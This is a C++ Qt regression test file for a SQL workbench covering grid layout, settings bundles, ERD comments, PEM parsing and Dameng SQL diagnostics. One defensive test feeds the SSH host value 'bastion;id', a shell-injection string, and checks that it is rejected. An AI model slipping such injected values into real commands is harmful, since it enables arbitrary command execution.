        QCOMPARE(quesail::buildProxySqlAdminTablesCatalogSql(QStringLiteral("stats")),
                 QStringLiteral("SHOW TABLES FROM `stats`;"));
    }

    // BL11, BL12, BL13, BL14, BL15: Grid layout reconciliation, pinned tables & search history, dropped SQL/ZIP queue, prefs, ERD comment merge
    {
        quesail::ui::GridColumnLayoutState saved;
        saved.orderedColumns = {QStringLiteral("email"), QStringLiteral("id"), QStringLiteral("dropped")};
        saved.hiddenColumns = {QStringLiteral("dropped"), QStringLiteral("email")};
        saved.columnWidthsPx.insert(QStringLiteral("email"), 220);
        saved.columnWidthsPx.insert(QStringLiteral("dropped"), 150);
        const auto reconciled = quesail::ui::reconcileGridColumnLayoutOnRefresh(
            saved, {QStringLiteral("id"), QStringLiteral("email"), QStringLiteral("created_at")});
        QCOMPARE(reconciled.orderedColumns, (QStringList{QStringLiteral("email"), QStringLiteral("id"), QStringLiteral("created_at")}));
        QCOMPARE(reconciled.hiddenColumns, QSet<QString>{QStringLiteral("email")});
        QVERIFY(!reconciled.columnWidthsPx.contains(QStringLiteral("dropped")));

        QCOMPARE(quesail::sortTablesWithPinnedFirst({QStringLiteral("users"), QStringLiteral("audit"), QStringLiteral("orders")},
                                                    {QStringLiteral("users")}, true),
                 (QStringList{QStringLiteral("users"), QStringLiteral("audit"), QStringLiteral("orders")}));
        QCOMPARE(quesail::upsertSavedSearchPattern({QStringLiteral("log"), QStringLiteral("user")}, QStringLiteral("user"), 5),
                 (QStringList{QStringLiteral("user"), QStringLiteral("log")}));

        const auto dropQueue = quesail::classifyDroppedSqlImportPaths(
            {QStringLiteral("/a/1.sql"), QStringLiteral("/a/bundle.zip"), QStringLiteral("/a/readme.txt"), QStringLiteral("/a/1.sql")});
        QCOMPARE(dropQueue.sqlFiles.size(), 1);
        QCOMPARE(dropQueue.zipArchives.size(), 1);
        QCOMPARE(dropQueue.ignoredFiles.size(), 1);

        ApplicationSettings s;
        s.disableAutoPkOrderOnPreview = true;
        s.showColumnTypeInGridHeader = true;
        s.capitalizeGeneratedTableAliases = true;
        const QByteArray bundle = exportSanitizedSettingsBundle(s);
        ApplicationSettings loaded;
        QVERIFY(importSanitizedSettingsBundle(bundle, loaded));
        QCOMPARE(loaded.disableAutoPkOrderOnPreview, true);
        QCOMPARE(loaded.showColumnTypeInGridHeader, true);
        QCOMPARE(loaded.capitalizeGeneratedTableAliases, true);

        quesail::er::Project proj;
        quesail::TableDefinition td;
        td.node.object = QStringLiteral("orders");
        quesail::TableColumn col;
        col.name = QStringLiteral("status");
        td.columns.append(col);
        proj.add(td);
        const int updated = quesail::er::mergeCommentsIntoErProject(
            proj,
            {{QStringLiteral("ORDERS"), QStringLiteral("Customer Orders")}},
            {{QStringLiteral("orders"), {{QStringLiteral("status"), QStringLiteral("Order State")}}}});
        QCOMPARE(updated, 2);
        QCOMPARE(proj.entities.at(0).table.comment, QStringLiteral("Customer Orders"));
        QCOMPARE(proj.entities.at(0).table.columns.at(0).comment, QStringLiteral("Order State"));
    }
}

void WorkbenchRegressionTest::testSprintBLBugFixesAndRegressions() {
    // Regression BL4 & BL5 & BL6: Reject SSH path traversal/shell injection; reject hyphen '2d' in PEM base64; invalid AI proxy scheme rejected
    {
        bool badSshThrew = false;
        try {
            quesail::SshCliTunnelSpec bad;
            bad.sshHost = QStringLiteral("bastion;id");
            bad.localPort = 5432;
            bad.remotePort = 5432;
            (void)quesail::buildNativeSshCliTunnelArgs(bad);
        } catch (const std::exception &) {
            badSshThrew = true;
        }
        QVERIFY(badSshThrew);
        QVERIFY(!quesail::isTailscaleSshHost(QStringLiteral("192.168.1.50")));

        QString err;
        const QByteArray badDer = quesail::extractPemCertificateDerBytes(
            QStringLiteral("-----BEGIN CERTIFICATE-----\nAQID-BAD\n-----END CERTIFICATE-----"), &err);
        QVERIFY(badDer.isEmpty());
        QVERIFY(err.contains(QStringLiteral("0x2d")));

        QVERIFY(!quesail::validateAiAssistantProxyUrl(QStringLiteral("ftp://proxy.internal:21")).valid);
    }

    // Regression BL1 & BL9: Reject null binary PK; non-MySQL endpoint is never ProxySQL
    {
        bool badBinThrew = false;
        try {
            (void)quesail::formatBinaryPrimaryKeyPredicate(quesail::DatabaseKind::PostgreSQL, QStringLiteral("id"), QByteArray{});
        } catch (const std::exception &) {
            badBinThrew = true;
        }
        QVERIFY(badBinThrew);
        QVERIFY(!quesail::isProxySqlAdminEndpoint(quesail::DatabaseKind::PostgreSQL, 6032));
    }
}

void WorkbenchRegressionTest::testDamengLiveDiagnosticsAndInsertHelperFastPath() {
    const auto cancel = std::make_shared<std::atomic_bool>(false);

    // 1. Valid Dameng SQL parses with no syntax errors (not bypassed to empty "由服务器校验").
    const auto okRes = checkEditorSql(
        QStringLiteral("SELECT 1 FROM DUAL"), quesail::DatabaseKind::Dameng, {}, {}, cancel);
    QVERIFY2(!okRes.status.contains(QStringLiteral("由服务器校验")), qPrintable(okRes.status));
    QVERIFY(std::none_of(okRes.diagnostics.cbegin(), okRes.diagnostics.cend(),
                         [](const SqlEditorDiagnostic &d) { return d.error; }));

    // 2. Broken Dameng SQL reports syntax diagnostics with underline range.
    const auto errRes = checkEditorSql(
        QStringLiteral("SELECT * FROM"), quesail::DatabaseKind::Dameng, {}, {}, cancel);
    QVERIFY(std::any_of(errRes.diagnostics.cbegin(), errRes.diagnostics.cend(),
                        [](const SqlEditorDiagnostic &d) { return d.error; }));

    // 3. findInsertColumnValuePair fast-path skips non-INSERT SQL cleanly and slices large multi-statement scripts.
    const auto noInsert = quesail::findInsertColumnValuePair(
        QStringLiteral("SELECT a, b FROM users WHERE id = 1"), 10, quesail::sql::Dialect::PostgreSQL);
    QVERIFY(!noInsert.valid);

    const QString bigPrefix = QString(20000, QLatin1Char(' ')) + QStringLiteral("SELECT 1;\n");
    const QString stmt = QStringLiteral("INSERT INTO items (code, label) VALUES ('k1', 'v1');");
    const QString fullSql = bigPrefix + stmt;
    const int labelPos = bigPrefix.size() + stmt.indexOf(QStringLiteral("label"));
    const auto hit = quesail::findInsertColumnValuePair(fullSql, labelPos, quesail::sql::Dialect::PostgreSQL);
    QVERIFY(hit.valid);
    QCOMPARE(hit.columnName, QStringLiteral("label"));
    QCOMPARE(hit.columnIndex, 1);
    QCOMPARE(fullSql.mid(hit.valStart, hit.valLength), QStringLiteral("'v1'"));
}

QTEST_MAIN(WorkbenchRegressionTest)
#include "workbench_regression_test.moc"
